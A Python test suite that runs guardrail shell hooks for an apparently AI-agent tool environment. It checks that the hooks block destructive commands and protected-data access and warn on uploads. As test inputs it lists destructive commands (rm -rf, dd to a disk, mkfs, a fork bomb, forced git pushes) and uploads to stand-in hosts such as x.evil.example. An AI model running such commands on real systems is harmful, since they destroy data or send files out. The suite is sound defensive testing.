"""Runs the shell hooks written in SKILL.md and references/research-recipes.md on invented payloads.

    python3 -I -m unittest discover -s tests          (from the skill folder)

Each script is cut out of the markdown exactly as a person would copy it, then
run the way the engine runs a command hook: `sh -c <script>` with the call as
JSON on stdin. Nothing here opens a path named in a payload. A refusal is exit
status 2; a pass is 0. Needs jq (the scripts need it too), and fails when it is
absent rather than skipping, because a skipped guardrail test hides a gap.
"""

import json
import os
import re
import shutil
import subprocess
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent.parent
SKILL = (HERE / "SKILL.md").read_text()
RECIPES = (HERE / "references" / "research-recipes.md").read_text()
SHELLS = [s for s in ("sh", "dash", "bash") if shutil.which(s)]


def script(markdown, name):
    m = re.search(r"# --- " + re.escape(name) + r" \((?:warn|block)\) ---\n(.*?)(?=\n    # --- |\n  Stop:|\n```)", markdown, re.S)
    assert m, f"rule {name} not found"
    lines = m.group(1).split("\n")
    start = next(i for i, l in enumerate(lines) if re.match(r"^\s*command: \|\s*$", l))
    body, indent = [], None
    for line in lines[start + 1:]:
        if not line.strip():
            body.append("")
            continue
        lead = len(line) - len(line.lstrip(" "))
        if indent is None:
            indent = lead
        if lead < indent:
            break
        body.append(line[indent:])
    return "\n".join(body).strip() + "\n"


def run(code, payload, shell="sh", path=None):
    env = {"PATH": path if path is not None else os.environ.get("PATH", ""), "HOME": "/nonexistent"}
    cmd = [shutil.which(shell) if path is None else "/bin/" + shell, "-c", code] if shell != "sh" else ["/bin/sh", "-c", code]
    data = payload if isinstance(payload, str) else json.dumps(payload)
    return subprocess.run(cmd, input=data, capture_output=True, text=True, env=env, timeout=30)


def shell_call(command, cwd="/work/proj", wd=None):
    ti = {"command": command}
    if wd is not None:
        ti["working_directory"] = wd
    return {"hook_event_name": "PreToolUse", "cwd": cwd, "tool_name": "developer__shell", "tool_input": ti}


def edit_call(path, key="path", sub="write", text="x"):
    return {"hook_event_name": "PreToolUse", "cwd": "/work/proj", "tool_name": "developer__text_editor",
            "tool_input": {"command": sub, key: path, "file_text": text}}


class Base(unittest.TestCase):
    def check(self, code, payload, expect, label=""):
        for sh in SHELLS:
            with self.subTest(shell=sh, case=label or str(payload)[:70]):
                p = run(code, payload, sh)
                self.assertEqual(p.returncode, expect, f"{label}: stderr={p.stderr!r} stdout={p.stdout!r}")
        return p

    def test_jq_is_present(self):
        self.assertTrue(shutil.which("jq"), "jq is required to test these hooks")


class DestructiveShell(Base):
    code = script(SKILL, "block-destructive-shell")

    def test_blocks(self):
        for c in ["rm -rf build", "rm -fr build", "rm -r -f build", "rm -f -r build", "rm -Rf build", "rm --recursive --force x",
                  "rm build -rf", "cd x && rm -rf .", "ls; rm -r --force y", "echo hi | xargs rm -rf",
                  "find . -name '*.tmp' -delete", "find data -type f -exec rm {} +", "git clean -fdx", "git clean -f -d", "git clean -xdf",
                  "git reset --hard HEAD~3", "git push --force origin main", "git push -f", "git push origin +main", "git push origin main --force",
                  "dd if=/dev/zero of=/dev/disk2", "mkfs.ext4 /dev/sda1", "chmod 777 /srv", "chmod -R 777 .", ":(){ :|: & };:"]:
            self.check(self.code, shell_call(c), 2, c)

    def test_allows(self):
        for c in ["rm file.txt", "rm -r emptydir", "rm -f one.txt", "ls -la", "git status", "git push origin feature", "git push --force-with-lease origin feature",
                  "git clean -n", "git reset --soft HEAD~1", "git clean -d --dry-run", "find . -name '*.py'", "chmod 644 a", "grep -rf patterns data"]:
            self.check(self.code, shell_call(c), 0, c)

    def test_message_names_the_rule_not_the_command(self):
        p = run(self.code, shell_call("rm -rf secret_folder_name"))
        self.assertEqual(p.returncode, 2)
        self.assertNotIn("secret_folder_name", p.stderr)

    def test_without_jq_this_general_rule_fails_open_as_documented(self):
        # engine-facts.md: only the data-protection recipes fail closed.
        p = run(self.code, shell_call("rm -rf x"), "sh", path="/nonexistent")
        self.assertEqual(p.returncode, 0)


class DebugCode(Base):
    code = script(SKILL, "warn-debug-code")

    def test_warns_on_debug_statements_only(self):
        for text, warn in [("console.log('x')", True), ("debugger;", True), ("breakpoint()", True), ("import pdb; pdb.set_trace()", True),
                           ("browser()", True), ("print('result')", False), ("print(df.head())", False), ("x <- print(1)", False), ("cat('hi')", False)]:
            p = run(self.code, edit_call("/work/proj/a.py", text=text))
            self.assertEqual(p.returncode, 0)
            self.assertEqual("systemMessage" in p.stdout, warn, text)


class SensitiveFiles(Base):
    code = script(SKILL, "block-sensitive-files")

    def test_path_and_file_path(self):
        for key in ("path", "file_path"):
            self.check(self.code, edit_call("/work/proj/.env", key=key), 2, key)
            self.check(self.code, edit_call("/work/proj/src/a.py", key=key), 0, key)


class RawDataReadOnly(Base):
    code = script(RECIPES, "raw-data-read-only")

    def test_refuses_writes(self):
        for pl, label in [(edit_call("data/raw/a.csv"), "editor path"), (edit_call("/work/proj/Data/Raw/a.csv", key="file_path"), "file_path alias, case"),
                          (edit_call("/work/proj/data//raw/./a.csv", sub="str_replace"), "slashes"),
                          (shell_call("rm data/raw/a.csv"), "rm"), (shell_call("echo x > data/raw/a.csv"), "redirect"),
                          (shell_call("sed -i s/a/b/ data/raw/a.csv"), "sed -i"), (shell_call("cp /tmp/x data/raw/"), "cp"),
                          (shell_call("rm a.csv", wd="data/raw"), "rm in the folder"), (shell_call("echo x > a.csv", wd="data/raw"), "redirect in the folder")]:
            self.check(self.code, pl, 2, label)

    def test_allows_reads_and_other_folders(self):
        for pl, label in [(edit_call("data/raw/a.csv", sub="view"), "view"), (shell_call("head -n 3 data/raw/a.csv"), "head"),
                          (shell_call("cat data/raw/a.csv 2>/dev/null"), "stderr redirect"), (edit_call("data/clean/a.csv"), "other folder"),
                          (shell_call("rm build/x"), "rm elsewhere"), (shell_call("echo x > out.txt"), "redirect elsewhere"),
                          (shell_call("ls data/rawness"), "name boundary")]:
            self.check(self.code, pl, 0, label)

    def test_fails_closed(self):
        self.assertEqual(run(self.code, shell_call("ls"), "sh", path="/nonexistent").returncode, 2)
        self.assertEqual(run(self.code, "not json").returncode, 2)


class GitAddOfData(Base):
    code = script(RECIPES, "block-git-add-of-data")

    def test_blocks_and_warns(self):
        for c in ["git add data/raw/a.csv", "git add -f results.csv", "git add --force x", "git add src && git add data/phi/x", "git -C repo add patients/", "git add PHI/"]:
            self.check(self.code, shell_call(c), 2, c)
        for c in ["git add -A", "git add .", "git add --all", "git add -u"]:
            p = self.check(self.code, shell_call(c), 0, c)
            self.assertIn("systemMessage", p.stdout)
        for c in ["git add src/phi_utils.py README.md", "git status", "echo add data", "git commit -m add"]:
            p = self.check(self.code, shell_call(c), 0, c)
            self.assertEqual(p.stdout, "", c)

    def test_fails_closed(self):
        self.assertEqual(run(self.code, shell_call("git add x"), "sh", path="/nonexistent").returncode, 2)
        self.assertEqual(run(self.code, "{").returncode, 2)


class Upload(Base):
    code = script(RECIPES, "warn-nonallowlisted-upload")

    def test_warns_on_unlisted_or_unreadable_destinations(self):
        for c in ["curl -d @results.json https://files.example.invalid/up", "curl -F file=@a.csv https://x.evil.example/u", "scp a.csv me@host.example.invalid:/tmp",
                  "rsync -av out/ me@box.example.invalid:/data", "aws s3 cp a.csv s3://bucket/a.csv", "curl -T a.csv $DEST", "gh gist create a.csv"]:
            p = self.check(self.code, shell_call(c), 0, c)
            self.assertIn("systemMessage", p.stdout, c)

    def test_quiet_for_downloads_and_listed_hosts(self):
        for c in ["curl -fsSL https://github.com/x/y/releases/download/v1/a.tar.gz -o a.tgz", "curl -sS https://pypi.org/simple/x/", "curl -d @a.json https://api.github.com/graphql",
                  "wget https://example.invalid/a.zip", "ls", "git push origin main"]:
            p = self.check(self.code, shell_call(c), 0, c)
            self.assertEqual(p.stdout, "", c)

    def test_host_text_cannot_inject_json(self):
        p = run(self.code, shell_call('curl -d @a https://x"},{"y.example.invalid/u'))
        self.assertEqual(p.returncode, 0)
        if p.stdout:
            json.loads(p.stdout)


class ProtectDataFolder(Base):
    code = script(RECIPES, "protect-data-folder")

    def test_refuses_names_cwd_and_content(self):
        for pl, label in [(shell_call("cat data/phi/a.csv"), "relative"), (shell_call("cat /work/proj/Data/PHI/a.csv"), "absolute, case"),
                          (shell_call("cat data//phi/./a.csv"), "slashes"), (shell_call("ls data/phi"), "the folder itself"),
                          (shell_call("cat a.csv", cwd="/work/proj/data/phi"), "cwd inside"), (shell_call("cat a.csv", wd="data/phi"), "working_directory inside"),
                          (edit_call("/work/proj/data/phi/n.txt", key="file_path"), "file_path alias"),
                          (edit_call("/tmp/x.sh", text="cat /work/proj/data/phi/a.csv"), "written content names it"),
                          ({"cwd": "/work/proj", "tool_name": "webdocuments__xlsx_tool", "tool_input": {"path": "data/phi/a.xlsx"}}, "another tool"),
                          ({"cwd": "/work/proj", "tool_name": "x__y", "tool_input": {"nested": [{"deep": "data/phi"}]}}, "nested value"),
                          (shell_call("cat phi/a.csv", wd="data"), "relative from the parent"), (shell_call("cat p*/a.csv", wd="data"), "glob from the parent"),
                          (shell_call("cat ../data/phi/a", wd="data"), "dot dot"), (shell_call("python3 -c 'print(1)'", wd="data"), "inline interpreter from the parent"),
                          (shell_call("echo ls | sh", wd="data"), "pipe into a shell from the parent"), (shell_call("cat $X/a", wd="data"), "variable from the parent")]:
            self.check(self.code, pl, 2, label)

    def test_allows_ordinary_calls(self):
        for pl, label in [(shell_call("ls src"), "ls"), (shell_call("cat data/phi_notes.md"), "name boundary"), (shell_call("grep -rn foo src"), "grep"),
                          (edit_call("/work/proj/src/a.py"), "edit"), (shell_call("ls", wd="data"), "parent without the folder"),
                          (shell_call("python3 script.py"), "script from the root"), (shell_call("cat x", wd="src"), "other folder")]:
            self.check(self.code, pl, 0, label)

    def test_fails_closed_and_does_not_echo_the_call(self):
        self.assertEqual(run(self.code, shell_call("ls"), "sh", path="/nonexistent").returncode, 2)
        self.assertEqual(run(self.code, "not json").returncode, 2)
        self.assertEqual(run(self.code, "").returncode, 2)
        p = run(self.code, shell_call("cat data/phi/jane_doe_1970.csv"))
        self.assertEqual(p.returncode, 2)
        self.assertNotIn("jane_doe", p.stderr)
        self.assertNotIn("jane_doe", p.stdout)


class FileShape(unittest.TestCase):
    def test_no_rewrite_hooks_are_generated(self):
        for text in (SKILL, RECIPES):
            for m in re.finditer(r"command: \|\n(.*?)(?=\n\s*- |\n```)", text, re.S):
                self.assertNotIn("updatedInput", m.group(1))
                self.assertNotIn("updated_input", m.group(1))

    def test_scripts_use_no_network_eval_or_logging(self):
        for text in (SKILL, RECIPES):
            for m in re.finditer(r"command: \|\n(.*?)(?=\n\s*- |\n```)", text, re.S):
                body = m.group(1)
                self.assertNotRegex(body, r"(^|[\s;|&])(eval|nc|wget|ssh|logger)\s", body[:80])
                self.assertNotRegex(body, r"(^|[;&|\s])curl\s+[^|\n]*https?://", body[:80])
                self.assertNotIn(">> /", body)
                self.assertNotIn("tee ", body)


if __name__ == "__main__":
    unittest.main()
